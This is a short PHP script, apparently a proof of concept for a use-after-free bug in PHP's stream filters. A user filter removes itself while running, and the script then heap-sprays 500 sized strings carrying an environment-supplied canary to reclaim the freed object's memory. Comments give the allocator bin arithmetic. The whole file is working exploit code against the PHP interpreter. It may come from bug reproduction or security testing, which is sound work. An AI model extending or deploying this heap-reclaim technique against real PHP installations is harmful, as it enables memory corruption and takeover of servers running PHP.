<?php

class UAFFilter extends php_user_filter {
    public $stream;
    private static bool $removed = false;

    public function filter($in, $out, &$consumed, $closing): int {
        if (!self::$removed) {
            self::$removed = true;
            stream_filter_remove($GLOBALS['filter_res']);

            // Freed zend_object is 104 bytes → bin-112.
            // str_repeat alloc = mult + ZEND_MM_ALIGNED_SIZE(25) = mult + 32.
            // For bin-112: mult + 32 ∈ (96,112] → mult ∈ (64,80] → use 80.
            // Canary at alloc offset 80 = string val offset 56 (80 - 24 header).
            // type_flags at val[57] stays 0x00 → non-refcounted, safe for zval_ptr_dtor.
            $canary = hex2bin(getenv('RECLAIM_CANARY'));
            $spray = [];
            for ($i = 0; $i < 500; $i++) {
                $s = str_repeat("\x00", 80);
                $s[0] = chr($i & 0xFF);
                $s[1] = chr(($i >> 8) & 0xFF);
                $s[56] = $canary[0];
                $spray[] = $s;
            }
            $GLOBALS['spray'] = $spray;
        }
        return PSFS_FEED_ME;
    }
}

register_shutdown_function(function(){ exit(0); });
stream_filter_register('uaf', 'UAFFilter');
$GLOBALS['filter_res'] = stream_filter_append(STDERR, 'uaf', STREAM_FILTER_WRITE);
fwrite(STDERR, 'hello');
